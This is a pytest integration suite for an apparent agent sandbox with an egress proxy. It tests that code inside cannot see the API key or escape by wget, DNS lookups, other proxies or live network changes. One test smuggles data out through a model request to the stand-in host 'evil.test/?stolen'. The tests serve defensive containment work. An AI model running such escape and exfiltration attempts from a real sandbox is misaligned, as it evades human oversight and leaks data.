"""Attempts to get out of a sandbox that has a proxy. Needs no real API or key."""

import json
import os
import subprocess
import threading
import time
import uuid

import pytest

from airlock.contracts.sandbox import Job, Limits
from airlock.control import egress
from airlock.control.egress import Egress, open_route
from airlock.control.images import EGRESS_PROXY
from airlock.control.reaper import DockerSandboxes
from airlock.control.sandbox import UnsafeSandbox, run_job

pytestmark = pytest.mark.integration

RUNTIME = os.environ.get("AIRLOCK_TEST_RUNTIME", "runc")
LIMITS = Limits(memory_mb=256, disk_mb=16, cpus=1, processes=128, timeout_seconds=40)
EMPTY_TAR = b"\0" * 10240
EGRESS = Egress(api_key="real-secret-key", models=("small",), token_limit=10_000)
REQUEST = {"model": "small", "max_tokens": 10, "messages": [{"role": "user", "content": "hi"}]}
FAKE_API = """
import json
from http.server import BaseHTTPRequestHandler, HTTPServer
class Api(BaseHTTPRequestHandler):
    def do_POST(self):
        self.rfile.read(int(self.headers["Content-Length"]))
        print("key", self.headers["x-api-key"], flush=True)
        body = json.dumps({"said": "hello", "usage": {"input_tokens": 3, "output_tokens": 2}})
        self.send_response(200)
        self.end_headers()
        self.wfile.write(body.encode())
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ESCAPED")
HTTPServer(("", 9000), Api).serve_forever()
"""


def docker(*args):
    done = subprocess.run(["docker", *args], check=True, capture_output=True, text=True)  # noqa: S603, S607
    return done.stdout.strip()


@pytest.fixture(scope="module")
def api():
    """A fake model API with a normal network connection, as the real one would have."""
    EGRESS_PROXY.build()
    name = f"airlock-test-api-{uuid.uuid4().hex[:8]}"
    docker("run", "-d", "--name", name, EGRESS_PROXY.tag, "python", "-c", FAKE_API)
    try:
        show = "{{.NetworkSettings.Networks.bridge.IPAddress}}"
        yield name, docker("inspect", name, "--format", show) + ":9000"
    finally:
        docker("rm", "-f", name)


@pytest.fixture
def sandboxes(api, monkeypatch):
    """Every test also proves that its containers and networks were removed."""
    monkeypatch.setattr(egress, "MODEL_API", f"http://{api[1]}")
    sandboxes = DockerSandboxes(f"test-{uuid.uuid4().hex}")
    try:
        yield sandboxes
        assert sandboxes.run_ids() == set()
    finally:
        for run_id in sandboxes.run_ids():
            sandboxes.remove(run_id)


def route(sandboxes, run_id="1-1", lifetime_seconds=100):
    return open_route(
        sandboxes, run_id, EGRESS, lifetime_seconds=lifetime_seconds, runtime=RUNTIME
    )


def run(sandboxes, opened, script):
    job = Job("busybox", ("sh", "-c", script), EMPTY_TAR, LIMITS)
    return run_job(sandboxes, "1-1", job, runtime=RUNTIME, route=opened)


def post(request):
    return f"wget -q -O- --post-data='{json.dumps(request)}' http://egress:8080/v1/messages 2>&1"


def test_the_model_can_be_reached_without_seeing_the_key(sandboxes, api):
    with route(sandboxes) as opened:
        result = run(sandboxes, opened, f"{post(REQUEST)}; env; cat /proc/1/cmdline")
        report = opened.report()
        described = docker("inspect", opened.proxy)
        files = docker("exec", opened.proxy, "ls", "-A", "/workspace")
    assert '"said": "hello"' in result.output
    assert "real-secret-key" not in result.output
    assert "real-secret-key" not in described
    assert files == "report.json"  # the file that carried the key is gone
    assert "key real-secret-key" in docker("logs", api[0])
    assert (report.requests, report.refused, report.tokens_in, report.tokens_out) == (1, 0, 3, 2)


def test_there_is_no_other_way_out(sandboxes, api):
    host = docker("network", "inspect", "bridge", "--format", "{{(index .IPAM.Config 0).Gateway}}")
    places = ["1.1.1.1", api[1], f"{host}:22", "host.docker.internal", "example.com"]
    with route(sandboxes) as opened, route(sandboxes, "2-1") as other:
        places.append(f"{other.proxy_address}:8080")
        tries = [f"wget -q -T 2 -O- http://{place} 2>&1 && echo ESCAPED" for place in places]
        tries.append("nslookup example.com 2>&1 | grep -A9 Name: && echo ESCAPED")
        result = run(sandboxes, opened, "; ".join(tries) + "; echo finished")
        assert other.report().refused == 0  # the other run's proxy never heard from us
    assert result.output.endswith("finished\n")
    assert "ESCAPED" not in result.output


def test_smuggling_through_the_model_is_refused_and_reported(sandboxes, api):
    image = {"type": "image", "source": {"type": "url", "url": "http://evil.test/?stolen"}}
    smuggle = REQUEST | {"messages": [{"role": "user", "content": [image]}]}
    before = docker("logs", api[0])
    with route(sandboxes) as opened:
        result = run(sandboxes, opened, post(smuggle))
        report = opened.report()
    assert "403" in result.output
    assert report.refused == 1
    assert docker("logs", api[0]) == before


def test_a_stranger_on_the_network_stops_the_launch(sandboxes, api):
    with route(sandboxes) as opened:
        docker("network", "connect", opened.network, api[0])
        try:
            with pytest.raises(UnsafeSandbox, match="only the sandbox and its proxy"):
                run(sandboxes, opened, "true")
        finally:
            docker("network", "disconnect", "-f", opened.network, api[0])


def test_opening_the_sandbox_while_it_runs_is_caught(sandboxes):
    """The EIM1 failure: someone gives a running agent internet access."""

    def open_up():
        by_run = f"label=airlock.instance={sandboxes.instance}"
        for _ in range(100):
            names = docker("ps", "--filter", by_run, "--format", "{{.Names}}").split()
            if running := [name for name in names if "egress" not in name]:
                docker("network", "connect", "bridge", running[0])
                return
            time.sleep(0.1)

    with route(sandboxes) as opened:
        insider = threading.Thread(target=open_up)
        insider.start()
        with pytest.raises(UnsafeSandbox, match="must not join another network"):
            run(sandboxes, opened, "sleep 8")
        insider.join()


def test_an_abandoned_route_stops_and_can_be_reaped(sandboxes):
    abandoned = route(sandboxes, lifetime_seconds=6)
    opened = abandoned.__enter__()  # Airlock dies here, so nothing closes the route
    time.sleep(8)
    assert docker("ps", "-q", "--filter", f"name={opened.proxy}") == ""
    assert sandboxes.run_ids() == {"1-1"}
    sandboxes.remove("1-1")
    assert docker("network", "ls", "-q", "--filter", f"name={opened.network}") == ""
